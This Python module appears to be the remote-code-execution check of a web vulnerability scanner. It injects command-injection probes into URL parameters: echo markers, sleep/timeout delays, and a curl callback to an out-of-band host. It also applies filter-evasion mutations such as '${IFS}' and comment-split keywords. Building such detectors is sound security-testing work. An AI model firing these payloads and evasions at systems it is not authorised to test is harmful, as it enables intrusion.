# core/oob/rce.py

import random
import time
import uuid
from urllib.parse import parse_qs, unquote, urlencode, urlparse, urlunparse

from core.logger import log_info
from core.models import Finding
from core.oob.oob_registry import registry
from core.scoring import calculate_risk, get_base_score
from core.validator import validate_finding


class RCEDetector:

    def __init__(self, request_engine):
        self.request_engine = request_engine

    def _build_local_engine(self):
        local_engine = self.request_engine.clone()
        local_engine.timeout = min(getattr(self.request_engine, "timeout", 10), 3)
        local_engine.retries = 0
        return local_engine

    def _mutate(self, payload):
        mutations = []

        mutations.append(payload.replace("sleep", "sl/**/eep"))
        mutations.append(payload.replace("echo", "ec/**/ho"))
        mutations.append(payload.replace("curl", "cu/**/rl"))
        mutations.append(payload.replace("wget", "wg/**/et"))

        mutations.append("".join(
            c.upper() if random.random() > 0.5 else c.lower()
            for c in payload
        ))

        mutations.append(payload.replace(" ", "${IFS}"))
        mutations.append(payload.replace(" ", "%09"))

        mutations.append(payload.replace(";", "%3B"))
        mutations.append(payload.replace("&&", "%26%26"))

        return list(set(mutations))

    def _inject(self, url, param, payload):
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)

        if param not in params:
            return None

        params[param] = [params[param][0] + payload]
        new_query = urlencode(params, doseq=True)

        return urlunparse(parsed._replace(query=new_query))

    def _anomaly_score(self, baseline, new_response):
        try:
            base_body = baseline.get("body", "")
            new_body = new_response.get("body", "")

            if not base_body or not new_body:
                return 0.0

            length_diff = abs(len(base_body) - len(new_body))
            ratio = length_diff / max(len(base_body), 1)

            status_diff = 1 if baseline.get("status_code") != new_response.get("status_code") else 0

            return min(1.0, ratio + (0.3 * status_diff))

        except Exception:
            return 0.0

    def _normalize_text(self, value):
        normalized = unquote(str(value or ""))
        normalized = normalized.replace("${IFS}", " ")
        normalized = normalized.replace("/**/", "")
        normalized = normalized.replace("%09", " ")
        return " ".join(normalized.lower().split())

    def _response_body(self, response):
        return str((response or {}).get("body", "") or "")

    def _response_contains_reflected_payload(self, response_body, payload):
        normalized_body = self._normalize_text(response_body)
        normalized_payload = self._normalize_text(payload).lstrip(";|& ").strip()

        if not normalized_payload:
            return False

        return normalized_payload in normalized_body

    def _looks_like_echo_execution(self, baseline_body, response_body, marker, payload):
        if marker not in response_body or marker in baseline_body:
            return False

        if self._response_contains_reflected_payload(response_body, payload):
            return False

        if f"echo {marker.lower()}" in self._normalize_text(response_body):
            return False

        return True

    def _timed_get(self, safe_get, target_url):
        start = time.time()
        response = safe_get(target_url)
        elapsed = time.time() - start
        return response, elapsed

    def _measure_baseline_times(self, safe_get, target_url, samples=3):
        times = []

        for _ in range(samples):
            response, elapsed = self._timed_get(safe_get, target_url)
            if response is None or response.get("error"):
                break
            times.append(elapsed)

        return times

    def _timing_confirmed(self, baseline_times, delay_samples):
        if len(baseline_times) < 2 or len(delay_samples) < 2:
            return False

        baseline_sorted = sorted(baseline_times)
        baseline_max = max(baseline_sorted)
        baseline_median = baseline_sorted[len(baseline_sorted) // 2]
        required_threshold = max(4.5, baseline_max + 3.0, baseline_median + 3.0)

        if not all(sample >= required_threshold for sample in delay_samples):
            return False

        if abs(delay_samples[0] - delay_samples[1]) > 1.5:
            return False

        return True

    def detect(self, url):

        findings = []

        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)

        if not params:
            log_info("[RCE] Validation skipped: no parameters on target URL")
            return findings

        local_engine = self._build_local_engine()

        max_requests = 30
        request_count = 0

        def safe_get(target_url):
            nonlocal request_count
            if request_count >= max_requests:
                return None
            request_count += 1
            return local_engine.get(target_url, use_cache=False)

        baseline_response = safe_get(url)
        if baseline_response is None or baseline_response.get("error"):
            log_info("[RCE] Validation skipped: baseline request failed")
            return findings

        baseline_body = self._response_body(baseline_response)
        baseline_status = baseline_response.get("status_code")
        baseline_times = self._measure_baseline_times(safe_get, url, samples=3)

        if baseline_times:
            baseline_sorted = sorted(baseline_times)
            baseline_summary = (
                f"median={baseline_sorted[len(baseline_sorted) // 2]:.2f}s "
                f"max={max(baseline_sorted):.2f}s"
            )
        else:
            baseline_summary = "unavailable"

        oob_base_url = "http://test.loopteck.com/oob.php"
        confirm_wait_seconds = 0

        evaluated_params = 0
        echo_confirmed_count = 0
        timing_confirmed_count = 0
        oob_confirmed_count = 0

        for param in params:
            if request_count >= max_requests:
                log_info("[RCE] Validation stopped early: request budget exhausted")
                break

            evaluated_params += 1
            param_confirmed = False

            echo_templates = [
                ";echo {marker}",
                "&& echo {marker}",
                "| echo {marker}",
                "& echo {marker}"
            ]

            for template in echo_templates:
                exec_marker = "RCE" + uuid.uuid4().hex[:6]
                base_payload = template.format(marker=exec_marker)
                variants = [base_payload] + self._mutate(base_payload)[:2]

                for variant in variants:
                    injected = self._inject(url, param, variant)
                    if not injected:
                        continue

                    response = safe_get(injected)
                    if response is None or response.get("error"):
                        continue

                    body = self._response_body(response)

                    if not self._looks_like_echo_execution(
                        baseline_body,
                        body,
                        exec_marker,
                        variant
                    ):
                        continue

                    operator = template.split("echo", 1)[0].strip()
                    control_marker = "CTRL" + uuid.uuid4().hex[:6]
                    control_payload = f"{operator}{control_marker}"
                    control_injected = self._inject(url, param, control_payload)
                    control_response = safe_get(control_injected) if control_injected else None
                    control_body = self._response_body(control_response)

                    if control_marker in control_body and control_marker not in baseline_body:
                        log_info(
                            f"[RCE] Echo candidate rejected for param={param}: control payload reflected marker"
                        )
                        continue

                    confirm_marker = "RCE" + uuid.uuid4().hex[:6]
                    confirm_payload = template.format(marker=confirm_marker)
                    confirm_injected = self._inject(url, param, confirm_payload)
                    confirm_response = safe_get(confirm_injected) if confirm_injected else None

                    if confirm_response is None or confirm_response.get("error"):
                        continue

                    confirm_body = self._response_body(confirm_response)

                    if not self._looks_like_echo_execution(
                        baseline_body,
                        confirm_body,
                        confirm_marker,
                        confirm_payload
                    ):
                        log_info(
                            f"[RCE] Echo candidate rejected for param={param}: confirmation marker not observed cleanly"
                        )
                        continue

                    base = get_base_score("critical")
                    conf = 0.99
                    risk = calculate_risk(base, conf)
                    evidence = (
                        f"two echo markers observed with negative control: "
                        f"{exec_marker}, {confirm_marker}"
                    )

                    findings.append(validate_finding(Finding(
                        vuln_type="rce_echo_confirmed",
                        severity="critical",
                        parameter=param,
                        url=confirm_injected,
                        confidence=conf,
                        risk_score=risk,
                        payload=confirm_payload,
                        evidence=evidence
                    )))
                    echo_confirmed_count += 1
                    param_confirmed = True
                    log_info(f"[RCE] Echo confirmation succeeded for param={param}")
                    break

                if param_confirmed:
                    break

            if param_confirmed:
                continue

            timing_payloads = [
                ("rce_time_based_linux", ";sleep 5", "Linux"),
                ("rce_time_based_windows", "&& timeout 5", "Windows"),
            ]

            for vuln_type, payload, label in timing_payloads:
                injected = self._inject(url, param, payload)
                if not injected:
                    continue

                primary_response, primary_elapsed = self._timed_get(safe_get, injected)
                if primary_response is None or primary_response.get("error"):
                    continue

                confirm_response, confirm_elapsed = self._timed_get(safe_get, injected)
                if confirm_response is None or confirm_response.get("error"):
                    continue

                delay_samples = [primary_elapsed, confirm_elapsed]
                anomalies = [
                    self._anomaly_score(baseline_response, primary_response),
                    self._anomaly_score(baseline_response, confirm_response),
                ]
                stable_behavior = (
                    primary_response.get("status_code") == baseline_status and
                    confirm_response.get("status_code") == baseline_status and
                    max(anomalies) <= 0.6
                )

                if self._timing_confirmed(baseline_times, delay_samples) and stable_behavior:
                    base = get_base_score("critical")
                    conf = 0.97
                    risk = calculate_risk(base, conf)
                    evidence = (
                        f"timing confirmed over baseline {baseline_summary}; "
                        f"observed={primary_elapsed:.2f}s,{confirm_elapsed:.2f}s"
                    )

                    findings.append(validate_finding(Finding(
                        vuln_type=vuln_type,
                        severity="critical",
                        parameter=param,
                        url=injected,
                        confidence=conf,
                        risk_score=risk,
                        payload=payload,
                        evidence=evidence
                    )))
                    timing_confirmed_count += 1
                    param_confirmed = True
                    log_info(
                        f"[RCE] {label} timing confirmation succeeded for param={param}: "
                        f"{primary_elapsed:.2f}s/{confirm_elapsed:.2f}s"
                    )
                    break

                log_info(
                    f"[RCE] {label} timing candidate rejected for param={param}: "
                    f"baseline={baseline_summary} observed={primary_elapsed:.2f}s/{confirm_elapsed:.2f}s "
                    f"stable={stable_behavior}"
                )

            if param_confirmed:
                continue

            if request_count >= max_requests:
                log_info("[RCE] OOB validation skipped: request budget exhausted")
                break

            token = uuid.uuid4().hex[:8]
            oob_url = f"{oob_base_url}/{token}"
            registry.register(token, timeout=60)

            base_payload = f";curl {oob_url}"
            variants = [base_payload] + self._mutate(base_payload)[:2]

            for variant in variants:
                injected = self._inject(url, param, variant)
                if not injected:
                    continue

                response = safe_get(injected)
                if response is None or response.get("error"):
                    continue

                log_info(f"[RCE] OOB attempt sent for param={param}: token={token}")

                if confirm_wait_seconds > 0:
                    confirmed = False

                    for _ in range(confirm_wait_seconds):
                        if registry.is_confirmed(token):
                            confirmed = True
                            break
                        time.sleep(1)

                    if confirmed:
                        base = get_base_score("critical")
                        conf = 0.99
                        risk = calculate_risk(base, conf)
                        evidence = f"confirmed OOB callback observed for token={token}"

                        findings.append(validate_finding(Finding(
                            vuln_type="rce_oob_confirmed",
                            severity="critical",
                            parameter=param,
                            url=injected,
                            confidence=conf,
                            risk_score=risk,
                            payload=variant,
                            evidence=evidence
                        )))
                        oob_confirmed_count += 1
                        param_confirmed = True
                        log_info(f"[RCE] OOB confirmation succeeded for param={param}: token={token}")
                    else:
                        log_info(f"[RCE] OOB attempt not confirmed for param={param}: token={token}")
                else:
                    log_info(f"[RCE] OOB confirmation window disabled for param={param}: token={token}")

                break

        log_info(
            f"[RCE] Validation summary: params={evaluated_params} | "
            f"echo={echo_confirmed_count} | "
            f"timing={timing_confirmed_count} | "
            f"oob={oob_confirmed_count}"
        )

        return findings
